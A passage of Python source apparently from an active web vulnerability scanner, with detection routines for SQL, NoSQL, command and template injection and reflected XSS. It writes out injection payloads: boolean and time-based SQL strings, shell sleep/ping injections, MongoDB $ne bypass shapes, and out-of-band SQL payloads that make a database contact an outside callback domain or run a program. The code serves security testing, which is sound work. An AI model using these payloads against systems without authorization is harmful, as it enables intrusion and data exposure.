_HEX_RUN = re.compile(r"[0-9A-Fa-f]{16,}")
_TOKENISH = re.compile(r"\d|[a-z][A-Z]")
_CHUNK = re.compile(r"(<[^>]*>)|\n|(?<=[,{}\[\]])")


def _mask_one(m: re.Match) -> str:
    run = m.group(1)
    if run is None or _TOKENISH.search(run):
        return "\x00"
    return _HEX_RUN.sub("\x00", run)      # a plain long word: only a hex run inside it is masked (as before)


def mask_dynamic(text: str) -> str:
    return _DYNAMIC.sub(_mask_one, text)


def chunks(text: str) -> list[str]:
    """``text`` cut into tags, text runs, lines and JSON items (stripped, empty ones dropped)."""
    return [t.strip() for t in _CHUNK.split(text) if t and t.strip()]


async def _bool_same(c: "Ctx") -> Callable[[Resp, Resp, list], bool]:
    """The "same answer" test of the boolean checks. When the baseline is byte-stable (or stable once dynamic values
    are masked) two answers are the same only if they are equal after removing the payload echoes: a small but real
    difference (a "Welcome back" line on a large page) counts. Otherwise the loose ``similar``.
    Two equal baselines do not prove a page is stable (a tip picked from 6 repeats once in 6): ``_bool_repeats``
    checks a hit again."""
    if c.baseline2 is None:
        c.baseline2 = await c.send(c.base.url, list(c.base.headers), c.base.body)
    b1, b2 = c.baseline, c.baseline2
    if b2.error or b1.status != b2.status:
        return similar
    if b1.text == b2.text:
        norm: Callable[[str], str] = lambda t: t  # noqa: E731
    elif mask_dynamic(b1.text) == mask_dynamic(b2.text):
        norm = mask_dynamic
    else:
        return similar

    def same(a: Resp, b: Resp, payloads: list) -> bool:
        return a.status == b.status and norm(strip_reflections(a.text, payloads)) == \
            norm(strip_reflections(b.text, payloads))
    return same


# A boolean hit is sent again with fresh values, eight true and eight false conditions (a page that shows one of two
# versions at random fits 1 time in 65536). The order never alternates for long, so a page that takes turns between two
# versions does not fit either.
_REPEAT_ORDER = tuple(c == "T" for c in "FTTFTFFTTFFTFTTF")
_REPEAT_MIN = 4               # right answers per side needed for a "firm" finding


def _fresh_values(digits: bool) -> tuple[str, str]:
    """Two different values for a repeated condition: single digits, or two consonants (no word)."""
    if digits:
        a, b = random.sample("123456789", 2)
        return a, b
    a = "".join(random.sample("bcdfghjkmnpqrstvwxz", 2))
    return a, a[::-1]


async def _bool_repeats(c: "Ctx", ip: "InsertionPoint", form: str, base_side: bool, same,
                        other: tuple[str, Resp]) -> Optional[str]:
    """Does a boolean hit hold when it is sent again? ``form`` holds ``{a}`` and ``{b}`` (true when equal);
    ``base_side`` is the condition that answers like the baseline; ``other`` is (payload, answer) of the other one.
    The confidence, or None: the difference was the page's own noise.

    Only an answer that is one of the two pages of the hit counts. Anything else (a block or captcha page, a login
    redirect, a stray 500, another tip of the day) says nothing about the condition. The hit is dropped when more than
    1 in 8 of the answers that count are the page of the opposite condition: a page that changes by chance or in turns
    gets about half of them wrong. Fewer misfits, or too few answers that count, make it tentative."""
    right, wrong = {True: 0, False: 0}, 0
    for cond in _REPEAT_ORDER:
        a, b = _fresh_values("'" not in form)
        payload = form.format(a=a, b=a if cond else b)
        r = await c.attack(ip, ip.value + payload)
        if r.error:
            continue
        like_base, like_other = same(r, c.baseline, [payload]), same(r, other[1], [payload, other[0]])
        if like_base == like_other:
            continue
        if like_base == (cond == base_side):
            right[cond] += 1
        else:
            wrong += 1
    if wrong * 8 > wrong + sum(right.values()):
        return None
    return "firm" if not wrong and min(right.values()) >= _REPEAT_MIN else "tentative"


def _repeat_note(confidence: str) -> str:
    return ("; repeated with fresh values" if confidence == "firm"
            else "; candidate, confirm manually: some repeats gave an unclear or a contrary answer")


# -- the scan context --------------------------------------------------------------------
@dataclass
class Ctx:
    base: Base
    send: Callable[[str, list, bytes], Awaitable[Resp]]
    report: Callable[..., None]
    oast_new: Callable[[str], Optional[str]]
    baseline: Resp
    stable: bool
    sleep_s: int = 5
    baseline2: Optional[Resp] = None  # a second baseline answer: the page's own noise (sent on demand if None)
    time_checks: bool = True
    timing_base: float = 0.0          # median baseline latency (s), set before timing checks
    # Renders a URL in headless Chromium and returns the page text (None: no browser).
    render: Optional[Callable[[str], Awaitable[Optional[str]]]] = None
    log: Callable[[str], None] = lambda _line: None

    async def attack(self, ip: InsertionPoint, value: str, raw: bool = False) -> Resp:
        url, headers, body = build(self.base, ip, value, raw)
        return await self.send(url, headers, body)

    async def send_body(self, body: bytes, cleanup: bool = False) -> Resp:
        """The base request with another body (everything else, scope and pacing included, as is). ``cleanup``: it
        undoes a change of the server's state, so it is sent even after the scan was cancelled."""
        more = {"cleanup": True} if cleanup else {}
        return await self.send(self.base.url, list(self.base.headers), body, **more)


def _snippet(text: str, needle: str, pad: int = 80) -> str:
    i = text.find(needle)
    if i < 0:
        return ""
    return text[max(0, i - pad): i + len(needle) + pad]


# -- checks -------------------------------------------------------------------------------
def _is_5xx(r: Optional[Resp]) -> bool:
    return r is not None and not r.error and r.status is not None and 500 <= r.status <= 599


async def _sqli_quote_parity(c: Ctx, ip: InsertionPoint, r_quote: Optional[Resp]) -> bool:
    """Candidate only: ``'`` → 5xx, ``''`` → the baseline status, twice over, and a
    non-quote suffix keeps the baseline status. Costs nothing unless ``'`` already gave 5xx."""
    bs = c.baseline.status
    if bs is None or c.baseline.error or 500 <= bs <= 599 or not _is_5xx(r_quote):
        return False
    one, two = ip.value + "'", ip.value + "''"
    r2 = await c.attack(ip, two)
    if r2.error or r2.status != bs:
        return False
    r1b = await c.attack(ip, one)          # repeated: a flaky server is not a finding
    if not _is_5xx(r1b):
        return False
    r2b = await c.attack(ip, two)
    if r2b.error or r2b.status != bs:
        return False
    ctl = ip.value + "".join(random.choice("abcdefghijklmnopqrstuvwxyz") for _ in range(random.choice((2, 3))))
    rc = await c.attack(ip, ctl)           # 500 on any odd suffix (int("1x")) is not SQL injection
    if rc.error or rc.status != bs:
        return False
    c.report("sqli", ip, one,
             f"candidate, confirm manually: quote parity changes the status (`{one}` → {r1b.status}, "
             f"`{two}` → {r2b.status}, twice; control `{ctl}` → {rc.status}); no SQL error text seen "
             f"(conditional-error SQL injection?)", r1b, "tentative")
    return True


async def check_sqli(c: Ctx, ip: InsertionPoint) -> None:
    base_err = passive.SQL_ERRORS.search(c.baseline.text)
    r_quote: Optional[Resp] = None
    for q in ("'", '"', "\\"):
        r = await c.attack(ip, ip.value + q)
        if q == "'":
            r_quote = r
        m = passive.SQL_ERRORS.search(r.text)
        if m and not base_err:
            c.report("sqli", ip, ip.value + q, f"error-based: {_snippet(r.text, m.group(0))}", r, "firm")
            return
    # boolean-based (needs a stable page)
    if c.stable:
        same = await _bool_same(c)
        pairs_str = [("' AND '1'='1", "' AND '1'='2"), ("' AND 'bw'='bw", "' AND 'bw'='wb")]
        pairs_num = [(" AND 1=1", " AND 1=2"), (" AND 7>3", " AND 7<3")]
        for pairs in ([pairs_str, pairs_num] if ip.value.lstrip("-").isdigit() else [pairs_str]):
            confirmed, last = 0, None
            pl = [x for pair in pairs for x in pair]
            for t, f in pairs:
                rt = await c.attack(ip, ip.value + t)
                rf = await c.attack(ip, ip.value + f)
                # every false answer alike: a one-off change of the page is not a false condition
                if (same(rt, c.baseline, [t, f]) and not same(rf, c.baseline, [t, f])
                        and not same(rf, rt, [t, f]) and (last is None or same(rf, last[3], pl))):
                    confirmed += 1
                    last = (t, f, rt, rf)
                else:
                    break
            sure = None
            if confirmed == len(pairs):
                t, f, rt, rf = last
                form = "' AND '{a}'='{b}" if pairs is pairs_str else " AND {a}={b}"
                sure = await _bool_repeats(c, ip, form, True, same, (f, rf))
            if sure:
                c.report("sqli", ip, ip.value + t,
                         f"boolean-based: '{t}' → same as baseline ({rt.status}, {len(rt.text)} B); "
                         f"'{f}' → different ({rf.status}, {len(rf.text)} B){_repeat_note(sure)}", rf, sure)
                return
    # conditional errors: a generic 500 page on an odd number of quotes, no SQL text
    await _sqli_quote_parity(c, ip, r_quote)
    # (time-based: check_sqli_time, run later on its own)
    # out-of-band
    dom = c.oast_new(f"sqli {ip.label}")
    if dom:
        for p in (f"'||(SELECT EXTRACTVALUE(xmltype('<?xml version=\"1.0\" encoding=\"UTF-8\"?><!DOCTYPE root [ <!ENTITY % r SYSTEM \"http://{dom}/\"> %r;]>'),'/l') FROM dual)--",
                  f"';exec master..xp_dirtree '//{dom}/a'--",
                  f"';copy (select '') to program 'nslookup {dom}'--",
                  f"' AND LOAD_FILE('\\\\\\\\{dom}\\\\a')-- -"):
            await c.attack(ip, ip.value + p)


# -- time-based checks --------------------------------------------------------------------
# "{N}" is the delay in seconds, "{N1}" the delay + 1 (ping counts), "{MS}" milliseconds.
# Our own constants.
SQLI_TIME_FORMS = ("'||pg_sleep({N})--", "' AND SLEEP({N})-- -", "'; WAITFOR DELAY '0:0:{N}'--",
                   "'||dbms_pipe.receive_message(('a'),{N})--", "' AND (SELECT {N} FROM (SELECT SLEEP({N}))x)-- -")
SQLI_TIME_FORMS_NUM = (" AND SLEEP({N})", ";SELECT pg_sleep({N})--")
CMDI_TIME_FORMS = ("||ping -c {N1} 127.0.0.1||", ";sleep {N};", "|sleep {N}", "$(sleep {N})", "`sleep {N}`",
                   "&& sleep {N} &&", "& ping -n {N1} 127.0.0.1 &")
NOSQLI_TIME_FORMS = ("';sleep({MS});'", "'||sleep({MS})||'", "' && sleep({MS}) && '1'=='1")
TIMING_SAMPLES = 5            # baseline requests that measure the target's own jitter
TIMING_NOISE_RATIO = 0.25     # skip timing when the jitter exceeds this share of the short delay


def _fill(form: str, n: int) -> str:
    return form.replace("{N1}", str(n + 1)).replace("{N}", str(n)).replace("{MS}", str(n * 1000))


def timing_delays(sleep_s: int) -> tuple[int, int]:
    """(long, short) delays: the second, shorter one must scale with the first."""
    return sleep_s, max(1, sleep_s // 2)


def timing_too_noisy(samples: list[float], sleep_s: int) -> bool:
    return max(samples) - min(samples) > TIMING_NOISE_RATIO * timing_delays(sleep_s)[1]


def _delay_fits(delta: float, n: int) -> bool:
    return 0.85 * n <= delta <= 2 * n + 3


async def _timed(c: Ctx, ip: InsertionPoint, form: str) -> Optional[str]:
    """Long delay seen, the 0-second control is fast, and a shorter delay scales with
    it → evidence text; else None. Latencies are measured against ``c.timing_base``."""
    n1, n2 = timing_delays(c.sleep_s)
    r1 = await c.attack(ip, ip.value + _fill(form, n1))
    d1 = r1.elapsed - c.timing_base
    if r1.error or not _delay_fits(d1, n1):
        return None
    r0 = await c.attack(ip, ip.value + _fill(form, 0))
    d0 = r0.elapsed - c.timing_base
    if r0.error or d0 >= 0.85 * n2:
        return None
    r2 = await c.attack(ip, ip.value + _fill(form, n2))
    d2 = r2.elapsed - c.timing_base
    if r2.error or not _delay_fits(d2, n2) or d1 - d2 < 0.5 * (n1 - n2):
        return None
    return (f"time-based: {n1}s → +{d1:.1f}s, {n2}s → +{d2:.1f}s, 0s control +{d0:.1f}s "
            f"(baseline median {c.timing_base:.2f}s)")


async def check_sqli_time(c: Ctx, ip: InsertionPoint) -> None:
    forms = SQLI_TIME_FORMS + (SQLI_TIME_FORMS_NUM if ip.value.lstrip("-").isdigit() else ())
    for form in forms:
        ev = await _timed(c, ip, form)
        if ev:
            p = ip.value + _fill(form, c.sleep_s)
            r = await c.attack(ip, p)
            c.report("sqli", ip, p, ev, r, "firm")
            return


async def check_cmdi_time(c: Ctx, ip: InsertionPoint) -> None:
    for form in CMDI_TIME_FORMS:
        ev = await _timed(c, ip, form)
        if ev:
            p = ip.value + _fill(form, c.sleep_s)
            r = await c.attack(ip, p)
            c.report("cmdi", ip, p, ev, r, "firm")
            return


async def check_nosqli_time(c: Ctx, ip: InsertionPoint) -> None:
    """MongoDB ``$where`` JavaScript ``sleep(ms)``: same sequential / control / proportional gate."""
    for form in NOSQLI_TIME_FORMS:
        ev = await _timed(c, ip, form)
        if ev:
            p = ip.value + _fill(form, c.sleep_s)
            r = await c.attack(ip, p)
            c.report("nosqli", ip, p, ev, r, "firm")
            return


TIME_CHECK_FUNCS = {"sqli": check_sqli_time, "cmdi": check_cmdi_time, "nosqli": check_nosqli_time}


# -- reflected XSS: where does the reflection land? ---------------------------------------
_XSS_WINDOW = 20_000                       # characters before a reflection that are parsed
_RAW_TEXT_TAGS = ("title", "textarea", "style")
_URL_ATTRS = frozenset({"href", "src", "action", "formaction", "data", "poster", "background",
                        "srcdoc", "xlink:href"})
_TAG_OPEN = re.compile(r"<[a-z]")


@dataclass(frozen=True)
class XssCtx:
    kind: str           # html | comment | rawtext | attr | script
    quote: str = ""     # open quote (attr value / JS string), "//" or "/*" in a JS comment, "" if none
    tag: str = ""       # rawtext element
    attr: str = ""      # attribute name ("" if the reflection is not in a value)


_ASCII_LOWER = {c: c + 32 for c in range(ord("A"), ord("Z") + 1)}
_JS_REGEX_BEFORE = frozenset("(,=:[!&|?{};+-*%<>~^")


def ascii_lower(s: str) -> str:
    """Lower case as HTML has it: only A-Z. ``str.lower`` also turns the Kelvin sign into k and changes the length of
    some text."""
    return s.translate(_ASCII_LOWER)


def _js_open_quote(code: str) -> str:
    """State at the end of the JS ``code``: the quote of an open string (' " `), ``//`` / ``/*`` inside a
    comment, "" in code. Honours escapes, ``//`` and ``/* */`` comments, the HTML-like ``<!--`` and line-start
    ``-->`` comments (legacy ``<script><!-- ... //-->``) and regex literals (heuristic: a ``/`` where an
    operand is expected), so a quote in a comment or a regex does not look like an open string."""
    st, i, n = "", 0, len(code)
    prev = ""                                   # last significant code character ("" at a line start / start)
    line_start = True                           # only whitespace / comments since the last newline
    no_regex = 0                                # no regex literal starts before this position
    while i < n:
        ch = code[i]
        if st in ("'", '"', "`"):
            if ch == "\\":
                i += 2
                continue
            if ch == st:
                st, prev = "", ch
            elif ch == "\n" and st != "`":     # a string never spans a raw newline (a syntax error otherwise)
                st, prev, line_start = "", "", True
        elif st == "//":
            if ch == "\n":
                st, line_start = "", True
        elif st == "/*":
            if code.startswith("*/", i):
                st = ""
                i += 2
                continue
        else:
            if ch in "\"'`":
                st, line_start = ch, False
            elif code.startswith("//", i) or code.startswith("/*", i):
                st = code[i:i + 2]
                i += 2
                continue
            elif code.startswith("<!--", i) or (line_start and code.startswith("-->", i)):
                st = "//"
                i += 3
                continue
            elif ch == "/" and i >= no_regex and (prev == "" or prev in _JS_REGEX_BEFORE):
                j, cls = i + 1, False           # skip a regex literal: /.../ with \ escapes and [...] classes
                while j < n and code[j] != "\n":
                    c2 = code[j]
                    if c2 == "\\":
                        j += 2
                        continue
                    if c2 == "[":
                        cls = True
                    elif c2 == "]":
                        cls = False
                    elif c2 == "/" and not cls:
                        break
                    j += 1
                if j >= n:                      # still open at the end: treat as code, not a string
                    return ""
                if code[j] == "/":
                    i, prev, line_start = j + 1, "/", False
                    continue
                prev = "/"                      # a newline before the closing /: it was a division after all, and
                no_regex = j                    # the line is not read again for its other slashes
            elif ch == "\n":
                prev, line_start = prev, True
            elif not ch.isspace():
                prev, line_start = ch, False
        i += 1
    return st


def _in_tag(tagtext: str) -> Optional[str]:
    """For text starting at a '<name', the open attribute quote ("" if none) while still
    inside the tag, or None if the tag was already closed by an unquoted '>'. A quote opens a value
    only right after ``=`` (``<a title=a"b`` is an unquoted value holding a quote, not a quoted one)."""
    q, last = "", ""
    for ch in tagtext:
        if q:
            if ch == q:
                q, last = "", ch
        elif ch in "\"'" and last == "=":
            q = ch
        elif ch == ">":
            return None
        elif not ch.isspace():
            last = ch
    return q


_NAME_END = " \t\n\f\r/>"                    # one of these ends a tag name: </title<b> and <title-x> are other tags
_RAW_OPEN = re.compile(rf"<(script|style|textarea|title)(?=[{_NAME_END}])")
_RAW_CLOSE = {t: re.compile(rf"</{t}(?=[{_NAME_END}])") for t in ("script", *_RAW_TEXT_TAGS)}
# the attribute whose value is open at the end of a tag's text; each run of name characters is tried only once
_ATTR_NAME = r"(?<![-a-z0-9_:.])[-0-9.]*([a-z_:][-a-z0-9_:.]*)\s*=\s*"
_ATTR_QUOTED = re.compile(_ATTR_NAME + "$")
_ATTR_UNQUOTED = re.compile(_ATTR_NAME + r"[^\s\"'>=]*$")


def _rfind_tag(lw: str, tag: str) -> int:
    """Where the last ``tag`` (``<name`` or ``</name``) with a complete name starts, or -1."""
    at = lw.rfind(tag)
    while at >= 0 and lw[at + len(tag):at + len(tag) + 1] not in tuple(_NAME_END):
        at = lw.rfind(tag, 0, at)
    return at


def _mask_raw(lw: str) -> str:
    """``lw`` (lower case) with the bodies of closed script / style / textarea / title elements blanked (same length):
    a ``<!--``, a quote or a ``<b`` inside them is text of that element, not markup. Linear: an end tag that is not
    there is looked for once."""
    out, done, pos, unclosed = [], 0, 0, set()
    while m := _RAW_OPEN.search(lw, pos):
        pos = m.end()
        if m[1] in unclosed:
            continue
        gt = lw.find(">", pos)
        if gt < 0:
            break
        end = _RAW_CLOSE[m[1]].search(lw, gt)
        if not end:
            unclosed.add(m[1])
            continue
        out += [lw[done:gt + 1], " " * (end.start() - gt - 1)]
        done = pos = end.start()
    return "".join(out) + lw[done:]


def xss_context(text: str, pos: int) -> XssCtx:
    """Parsing context of ``text`` at ``pos`` (a light HTML tokenizer, enough for scanning)."""
    start = max(0, pos - _XSS_WINDOW)
    w = text[start:pos]
    lw = ascii_lower(w)
    so = _rfind_tag(lw, "<script")
    if so > _rfind_tag(lw, "</script"):
        gt = lw.find(">", so)
        before = _mask_raw(lw[:so])
        # inside a script element a <!-- does not open a comment (only JS's own line comment); the open
        # <script itself only counts when it is not inside an HTML comment
        if gt != -1 and not before.rfind("<!--") > before.rfind("-->"):
            return XssCtx("script", quote=_js_open_quote(w[gt + 1:]))
    lw = _mask_raw(lw)
    if lw.rfind("<!--") > lw.rfind("-->"):
        return XssCtx("comment")
    for tag in _RAW_TEXT_TAGS:
        o = _rfind_tag(lw, "<" + tag)
        if o > _rfind_tag(lw, "</" + tag) and lw.find(">", o) != -1:
            return XssCtx("rawtext", tag=tag)
    opens = list(_TAG_OPEN.finditer(lw))
    if opens:
        lt = opens[-1].start()
        tagtext = lw[lt:]
        q = _in_tag(tagtext)
        if q is not None:
            m = _ATTR_QUOTED.search(tagtext[:tagtext.rfind(q)]) if q else _ATTR_UNQUOTED.search(tagtext)
            return XssCtx("attr", quote=q, attr=m.group(1) if m else "")
    return XssCtx("html")


def describe_xss_context(c: XssCtx) -> str:
    if c.kind == "html":
        return "an HTML text node"
    if c.kind == "comment":
        return "an HTML comment"
    if c.kind == "rawtext":
        return f"the raw text of a <{c.tag}> element"
    if c.kind == "attr":
        name = f"the {c.attr} attribute" if c.attr else "a tag"
        return f"a {c.quote}-quoted value of {name}" if c.quote else f"an unquoted value of {name}"
    if c.quote in ("//", "/*"):
        return "a JS comment inside <script>"
    return f"a {c.quote}-quoted JS string inside <script>" if c.quote else "JS code inside <script>"


def xss_breakout_hint(c: XssCtx) -> str:
    """An example marker suffix that leaves context ``c`` (the scanner's first probe for it)."""
    return _xss_probes(c, "zq")[0][0]


_BREAK_CHARS = "<>\"'"


def reflection_breaks_out(text: str, marker: str, limit: int = 10) -> tuple[bool, list[XssCtx]]:
    """Whether a verbatim occurrence of ``marker`` in ``text`` changes how the page is parsed: the context
    (kind, open quote, raw-text element) at some point inside the marker differs from the context where it
    starts. A quote in a text node or in a value quoted with the other quote, a < inside <textarea>/<title>/
    <style> or a JS string, an escaped quote in a JS string: no change, so the echo proves nothing. Moving
    only into an HTML or JS comment does not count either. Returns (breaks, contexts the marker starts in)."""
    seen: list[XssCtx] = []
    n = len(marker)
    ks = sorted({n} | {j + d for j, ch in enumerate(marker) if ch in _BREAK_CHARS for d in (1, 2) if j + d <= n})
    for i, m in enumerate(re.finditer(re.escape(marker), text)):
        if i >= limit:
            break
        c0 = xss_context(text, m.start())
        if c0 not in seen:
            seen.append(c0)
        for k in ks:
            c = xss_context(text, m.start() + k)
            if (c.kind, c.quote, c.tag) == (c0.kind, c0.quote, c0.tag):
                continue
            if c.kind == "comment" or (c.kind == "script" and c.quote in ("//", "/*")):
                continue
            return True, seen
    return False, seen


def _xss_contexts(text: str, canary: str, limit: int = 3) -> list[XssCtx]:
    out: list[XssCtx] = []
    for i, m in enumerate(re.finditer(re.escape(canary), text)):
        if i >= 10 or len(out) >= limit:
            break
        c = xss_context(text, m.start())
        if c not in out:
            out.append(c)
    return out


def _xss_probes(c: XssCtx, mark: str) -> list[tuple[str, str, bool]]:
    """(payload suffix, literal that must come back, whether it must sit in the same quote)."""
    if c.kind == "html":
        return [(f"<{mark}>", f"<{mark}>", False)]
    if c.kind == "comment":
        return [(f"--><{mark}>", f"--><{mark}>", False)]
    if c.kind == "rawtext":
        return [(f"</{c.tag}><{mark}>", f"</{c.tag}><{mark}>", False)]
    if c.kind == "attr":
        if c.quote:
            return [(f"{c.quote} {mark}=1", f"{c.quote} {mark}=1", True)]
        return [(f" {mark}=1", f" {mark}=1", True), (f"><{mark}>", f"><{mark}>", True)]
    # script
    probes = [(f"</script><{mark}>", f"</script><{mark}>", False)]
    if c.quote == "/*":                   # inside a JS block comment
        probes.insert(0, (f"*/;{mark}(1);/*", f"*/;{mark}(1);", True))
    elif c.quote == "//":                 # inside a JS line comment: only a raw newline ends it
        probes.insert(0, (f"\n;{mark}(1);", f"\n;{mark}(1);", True))
    elif c.quote:
        probes.insert(0, (f"{c.quote}-{mark}-{c.quote}", f"{c.quote}-{mark}", True))
    else:
        probes.insert(0, (f";{mark}(1);", f";{mark}(1);", True))
    return probes


def _found_in_context(text: str, literal: str, c: XssCtx, same_quote: bool) -> bool:
    """``literal`` occurs at a position whose context is ``c`` (kind, and quote if asked)."""
    for i, m in enumerate(re.finditer(re.escape(literal), text)):
        if i >= 10:
            break
        at = xss_context(text, m.start())
        if at.kind == c.kind and (not same_quote or at.quote == c.quote):
            return True
    return False


def _tentative(c: XssCtx) -> Optional[str]:
    if c.kind == "attr" and c.attr.startswith("on"):
        return f"reflected inside the {c.attr} event handler"
    if c.kind == "attr" and c.attr in _URL_ATTRS:
        return f"reflected inside the {c.attr} attribute"
    if c.kind == "script" and not c.quote:
        return "reflected into script code"
    return None


async def check_xss(c: Ctx, ip: InsertionPoint) -> None:
    canary = "bw" + _rand(8)
    r = await c.attack(ip, ip.value + canary)
    if canary not in r.text or _not_markup(r):
        return
    tentative: Optional[tuple[str, Resp]] = None
    for ctx in _xss_contexts(r.text, canary):
        for suffix, literal, same_quote in _xss_probes(ctx, "bwx" + _rand(5)):
            payload = ip.value + canary + suffix
            rr = await c.attack(ip, payload)
            # canary + literal contiguous: an escape inserted between them (\' in a JS
            # string) or any encoding breaks the match.
            if _found_in_context(rr.text, canary + literal, ctx, same_quote):
                where = ctx.kind + (f" ({ctx.attr})" if ctx.attr else "") + (f" quote {ctx.quote}" if ctx.quote else "")
                c.report("xss", ip, payload, f"context: {where}; probe returned unencoded in the same context: "
                         f"{_snippet(rr.text, literal, 60)}", rr, "firm")
                return
        if ctx.kind == "attr" and ctx.attr in _URL_ATTRS - {"srcdoc"}:
            # The value may *be* the URL: try a javascript: URL as the whole value.
            js = f"javascript:bwx{_rand(5)}(1)"
            rr = await c.attack(ip, js)
            for m in re.finditer(re.escape(js), rr.text):
                at = xss_context(rr.text, m.start())
                if at.kind == "attr" and at.attr == ctx.attr and rr.text[:m.start()].rstrip()[-1:] in ("=", '"', "'"):
                    c.report("xss", ip, js, f"context: {ctx.attr} attribute value is the injected javascript: URL: "
                             f"{_snippet(rr.text, js, 60)}", rr, "firm")
                    return
        why = _tentative(ctx)
        if why and tentative is None:
            tentative = (why, r)
    if tentative:
        c.report("xss", ip, ip.value + canary, f"{tentative[0]}; no breakout confirmed, check by hand: "
                 f"{_snippet(tentative[1].text, canary, 60)}", tentative[1], "tentative")


async def check_ssti(c: Ctx, ip: InsertionPoint) -> None:
    a, b = random.randint(1000, 9999), random.randint(1000, 9999)
    prod = str(a * b)
    if prod in c.baseline.text:
        return
    for tpl in ("{{%d*%d}}", "${%d*%d}", "<%%= %d*%d %%>", "#{%d*%d}", "*{%d*%d}", "${{%d*%d}}",
                "}}{{%d*%d}}", "{%%print(%d*%d)%%}", "@(%d*%d)"):
        p = tpl % (a, b)
        for val in (ip.value + p, p):
            r = await c.attack(ip, val)
            if prod in r.text:
                c.report("ssti", ip, val, f"'{p}' evaluated to {prod}: {_snippet(r.text, prod, 60)}", r, "firm")
                return


# -- NoSQL injection (MongoDB) -------------------------------------------------------------
MONGO_ERRORS = re.compile(
    r"(?i)MongoError|MongoServerError|MongoParseError|MongoDB|BSONError|\bBSON\b|"
    r"\$where\b|\$regex requires|unknown (?:top level )?operator|CastError: Cast to|E11000 duplicate key|"
    r"can't canonicalize query|JSInterpreterFailure|\bBadValue\b")
# Generic JS/Python syntax errors: only a weak hint (any JSON parser or template can say this).
MONGO_WEAK = re.compile(r"(?i)SyntaxError: (?:unterminated string|missing|invalid|unexpected)|unterminated string literal")
# ... and never a hint when the message comes from a JSON parser or Python itself.
_NOT_MONGO_SYNTAX = re.compile(r"(?i)JSON|Traceback \(most recent|File \"[^\"]+\.py\"|invalid syntax|Unexpected (?:token|end)")
NOSQLI_AND = (("' && '1'=='1", "' && '1'=='2"), ("' && 'bw'=='bw", "' && 'bw'=='wb"))     # (true, false)
NOSQLI_OR = (("'||'1'=='1", "'||'1'=='2"), ("'||'bw'=='bw", "'||'bw'=='wb"))              # (true, false)


def _op_request(base: Base, ip: InsertionPoint, op: str, val: str) -> Optional[tuple[str, list, bytes]]:
    """The base request with ``ip`` replaced by the operator ``{op: val}`` — a JSON object
    in a JSON body, ``name[op]=val`` in a query string / urlencoded body."""
    if ip.layers:
        return None
    url, headers, body = base.url, list(base.headers), base.body
    if ip.kind == "json":
        obj = json.loads(body)
        if ip.path:
            _json_set(obj, ip.path, {op: val})
        else:
            obj[ip.name] = {op: val}
        return url, headers, json.dumps(obj).encode("utf-8")
    if ip.kind in ("query", "body"):
        src = urlsplit(url).query if ip.kind == "query" else body.decode("utf-8", "replace")
        new = _replace_part(src, ip.index, lambda p: f"{p.split('=', 1)[0]}[{op}]={_enc(val)}")
        if new is None:
            return None
        if ip.kind == "query":
            sp = urlsplit(url)
            return urlunsplit((sp.scheme, sp.netloc, sp.path, new, sp.fragment)), headers, body
        return url, headers, new.encode("utf-8")
    return None


def _same_as_baseline(c: Ctx, r: Resp, payloads: list[str]) -> bool:
    if r.error or r.status != c.baseline.status:
        return False
    return not c.stable or similar(r, c.baseline, payloads)


def _success_like(c: Ctx, r: Resp, payloads: list[str]) -> bool:
    """An answer that is no error and differs from the (failed) baseline: another status
    (401 → 200 / 302), a new session cookie, or - on a stable page - another body."""
    if r.error or r.status is None or r.status >= 400 or MONGO_ERRORS.search(r.text):
        return False
    b = c.baseline
    if r.status != b.status or (r.header("set-cookie") and not b.header("set-cookie")):
        return True
    return c.stable and not similar(r, b, payloads)


async def _nosqli_operator(c: Ctx, ip: InsertionPoint) -> None:
    if ip.kind not in ("json", "query", "body") or ip.layers:
        return
    rv, cv = "bw" + _rand(8), "bw" + _rand(8)
    pl = [rv, cv, "$ne", "$eq", "$regex"]

    async def go(op: str, val: str) -> Resp:
        return await c.send(*_op_request(c.base, ip, op, val))

    r_ne = await go("$ne", rv)
    if not _success_like(c, r_ne, pl):
        return
    # control: the same shape with an operator that must NOT match leaves the answer as it was
    r_eq = await go("$eq", cv)
    if not _same_as_baseline(c, r_eq, pl) or similar(r_ne, r_eq, pl):
        return
    r_re = await go("$regex", ".*")
    both = _success_like(c, r_re, pl) and not similar(r_re, r_eq, pl)
    shape = (f'{{"$ne": "{rv}"}}' if ip.kind == "json" else f"{ip.name}[$ne]={rv}")
    c.report("nosqli", ip, shape,
             f"operator injection: $ne → {r_ne.status}, {len(r_ne.text)} B (baseline {c.baseline.status}, "
             f"{len(c.baseline.text)} B); $eq control → baseline-like; "
             + ("$regex .* → also differs from the control" if both else "$regex .* did not confirm"),
             r_ne, "firm" if both else "tentative")


async def check_nosqli(c: Ctx, ip: InsertionPoint) -> None:
    if not MONGO_ERRORS.search(c.baseline.text):
        for q in ("'", '"', "\\", "{", "$", "';"):
            r = await c.attack(ip, ip.value + q)
            m = MONGO_ERRORS.search(r.text)
            if m:
                c.report("nosqli", ip, ip.value + q, f"error-based: {_snippet(r.text, m.group(0))}", r, "firm")
                return
            w = MONGO_WEAK.search(r.text)
            if w and not _NOT_MONGO_SYNTAX.search(r.text) and not MONGO_WEAK.search(c.baseline.text):
                c.report("nosqli", ip, ip.value + q,
                         f"generic syntax error (no Mongo-specific signature): {_snippet(r.text, w.group(0))}",
                         r, "tentative")
                return
    if c.stable:
        # AND: true ≈ baseline, false differs. OR: false ≈ baseline, true differs. Two
        # independent pairs of one form must both hold; reflections are removed first.
        same = await _bool_same(c)
        for forms, mode in ((NOSQLI_AND, "&&"), (NOSQLI_OR, "||")):
            last = None
            pl = [x for pair in forms for x in pair]
            for t, f in forms:
                rt = await c.attack(ip, ip.value + t)
                rf = await c.attack(ip, ip.value + f)
                keep, other = (rt, rf) if mode == "&&" else (rf, rt)
                prev = None if last is None else (last[3] if mode == "&&" else last[2])
                if (same(keep, c.baseline, [t, f]) and not same(other, c.baseline, [t, f])
                        and not same(rf, rt, [t, f]) and (prev is None or same(other, prev, pl))):
                    last = (t, f, rt, rf)
                else:
                    last = None
                    break
            sure = None
            if last:
                t, f, rt, rf = last
                and_ = mode == "&&"
                sure = await _bool_repeats(c, ip, "' && '{a}'=='{b}" if and_ else "'||'{a}'=='{b}", and_, same,
                                           (f, rf) if and_ else (t, rt))
            if sure:
                c.report("nosqli", ip, ip.value + t,
                         f"boolean JS ({mode}): '{t}' → {rt.status}, {len(rt.text)} B; '{f}' → {rf.status}, "
                         f"{len(rf.text)} B; baseline {c.baseline.status}, {len(c.baseline.text)} B{_repeat_note(sure)}",
                         rt if mode == "||" else rf, sure)
                return
    await _nosqli_operator(c, ip)
    # (time-based $where sleep: check_nosqli_time, run later on its own)


